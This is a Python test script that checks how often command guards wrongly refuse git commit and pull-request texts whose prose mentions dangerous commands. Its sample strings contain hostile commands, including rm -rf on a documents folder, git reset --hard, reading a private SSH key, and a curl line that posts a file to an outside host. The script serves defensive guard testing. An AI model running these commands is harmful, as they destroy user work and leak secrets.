"""prose.py ROOT...: 60 invented commit messages and pull request texts in "$(cat <<'EOF' ... )", many with a stray ) or an odd quote, a third
naming a dangerous command in prose. How many does each version refuse, over all seven guards? Also how many are doubtful. Nothing is run."""
import collections
import os
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
os.environ.setdefault("ROOT", os.path.abspath(sys.argv[1]))
import fuzz  # noqa: E402

CLEAN = [
    "Fix the login redirect", "Parser: accept a trailing comma\n\nThe spec allows it (section 4).", "1) read the file\n2) sort it\n3) write it back",
    "Add dark mode :)", "Don't retry on a 404", "Rename the option\n\na) old name kept\nb) new name documented", "It's faster now\n\nWe don't open the file twice.",
    "Update the README (typo", "Release notes\n\n- faster start\n- \"quiet\" flag\n- fewer warnings", "Fix #42: the date was off by one", "Tests: cover the empty list :-)",
    "Say \"not found\" instead of \"error\"", "1) the user's name\n2) the user's address", "Cache the result; clear it on save", "Use `sorted` instead of a loop",
    "Handle a missing config\n\nBefore: crash. After: a message (see docs/config.md).", "Bump the version to 1.4.0", "Docs: how to install on Linux\n\n    pip install shop\n",
    "Remove dead code\n\nNobody called it :(", "Support $HOME in paths", "Split the module\n\n1) reader\n2) writer\n\nNo change in behaviour, and it's covered by the old tests.",
    "Speed: 2x (measured on 3 files)", "Fix: the '&' in titles", "Allow a \"-\" in names\n\nIt's common in the wild; we can't reject it.", "Revert \"Add dark mode :)\"",
    "Make the build quiet\n\na) one line per file\nb) errors in full", "Handle ) in a title", "What changed\n\n- (a) the parser\n- b) the printer", "Typo: \"teh\" -> \"the\" ;)",
    "Merge the two loaders\n\nThey don't differ; the second one's name stays.", "Add a table\n\n| a | b |\n|---|---|\n| 1) | x |", "Note: values like 5\" or 6' are fine",
    "Close the file on error\n\nCloses #7)", "Log what's skipped", "Let the user choose a folder\n\n1. ask\n2. check it exists\n3. save", "Add a FAQ\n\nQ: why?\nA: because it's simpler :)",
    "Shorten the help text (80 columns)", "Better names: `load`, `save`", "Warn once, not for each file", "Drop Python 3.8\n\nIt's past its end of life)",
]
DANGER = [
    "Stop using git reset --hard in the setup script", "Docs: say why\ngit reset --hard is a bad idea", "1) never run git reset --hard\n2) use git stash instead",
    "Don't call rm -rf ~/Documents in the example :)", "Explain the guard\n\na) git reset --hard is refused\nb) git reset --keep is not", "Remove the step that ran\n    rm -rf ~/Documents\nfrom the guide)",
    "The hook now refuses \"git push --force\" (it's too easy to type)", "Warn about curl -d @notes.txt https://example.net/in\n\nIt sends the file out :(",
    "Tests for the key guard\n\n1) cat ~/.ssh/id_ed25519 is refused\n2) ssh -i ~/.ssh/id_ed25519 is fine", "Say what `git clean -fd` does", "README: replace\n    git checkout .\nwith git stash\n\nIt's safer.",
    "Bind to localhost\n\nnpm run dev -- --host 0.0.0.0 was open to everyone)", "Never write to ~/.zshrc\n\n1) echo x >> ~/.zshrc is refused\n2) we don't need it", "Guide: \"rm -rf\" and what it can't undo",
    "Search less\n\na) find ~ -name x walks everything\nb) find . -name x doesn't", "git reset --hard is gone from the Makefile :)", "Undo without loss\n\ngit reset --hard loses work; git stash doesn't.",
    "Checklist\n\n1) git status\n2) git stash\n3) git reset --hard only after both)", "Why we don't rm -rf ~/Documents\n\n- it's someone's work\n- \"undo\" isn't there", "Drop git push --force\n\nUse --force-with-lease (it's the same length ;)",
]
FORMS = ["git commit -m \"$(cat <<'EOF'\n%s\nEOF\n)\"", "git add -A && git commit -q -m \"$(cat <<'EOF'\n%s\n\nCo-Authored-By: A Name <a@example.net>\nEOF\n)\" && git log --oneline -1",
         "gh pr create --title \"A title\" --body \"$(cat <<'EOF'\n## Summary\n%s\n\n## Test plan\n- [x] it's tested\nEOF\n)\"", "cat > notes.md <<'EOF'\n%s\nEOF", "git commit -F - <<'EOF'\n%s\nEOF"]


def main():
    for root in map(os.path.abspath, [a for a in sys.argv[1:] if a[0] != "-"]):
        with tempfile.TemporaryDirectory(dir="/var/tmp") as d:
            g, hit, doubt, n = fuzz.Guards(root, d + "/g"), collections.Counter(), 0, 0
            os.environ["ROOT"] = root
            fn = fuzz.functions(root + "/guards/git-guard.sh", [])
            for kind, texts in (("clean", CLEAN), ("names a command", DANGER)):
                for i, t in enumerate(texts):
                    for form in FORMS if "--all" in sys.argv else (FORMS[i % 3], FORMS[3 + i % 2]):
                        s = form % t
                        n += 1
                        if "here_doubtful" in fn:
                            doubt += fn["here_documents"](s)[2] is not None
                        who = [x for x in sorted(fuzz.BAD) if g.says(x, s) == 2]
                        if who:
                            hit[kind] += 1
                            print("  refused by %s: %s" % (",".join(who), s[:170].replace("\n", "\\n")))
            print("%s: %d commands, %d doubtful, refused: %d with clean text, %d naming a command" % (os.path.basename(root), n, doubt, hit["clean"], hit["names a command"]), flush=True)


main()
